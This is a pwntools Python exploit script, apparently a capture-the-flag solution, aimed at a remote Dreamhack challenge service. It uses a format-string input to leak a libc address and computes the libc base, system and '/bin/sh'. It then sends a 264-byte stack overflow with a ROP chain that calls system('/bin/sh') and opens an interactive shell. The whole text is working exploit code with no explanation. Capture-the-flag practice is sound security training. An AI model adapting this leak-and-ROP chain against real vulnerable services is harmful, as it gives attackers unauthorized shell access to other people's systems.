from pwn import *
HOST, PORT = "host3.dreamhack.games", 22682
p = remote(HOST, PORT)

p.sendlineafter(b"your name > ", b"%p.%p.%p.")
p.recvuntil(b"Hi! ")
line = p.recvline().strip()
values = [int(x, 16) for x in line.split(b".") if x]

leak = values[2]
libc_base = leak - 0x46f4c
assert libc_base & 0xfff == 0

libc = ELF("libc_extract/lib/libc.so")
libc.address = libc_base

system = libc.sym['system']
binsh  = next(libc.search(b"/bin/sh\x00"))
gadget_a = libc_base + 0x21758
gadget_b = libc_base + 0x21754

log.info(f"libc_base = {hex(libc_base)}")
log.info(f"system    = {hex(system)}")
log.info(f"binsh     = {hex(binsh)}")

OFFSET = 264

payload  = b"A" * OFFSET
payload += p64(gadget_a)
payload += p64(binsh)
payload += p64(gadget_b)
payload += p64(0)
payload += p64(system)

p.sendlineafter(b"> ", payload)
p.interactive()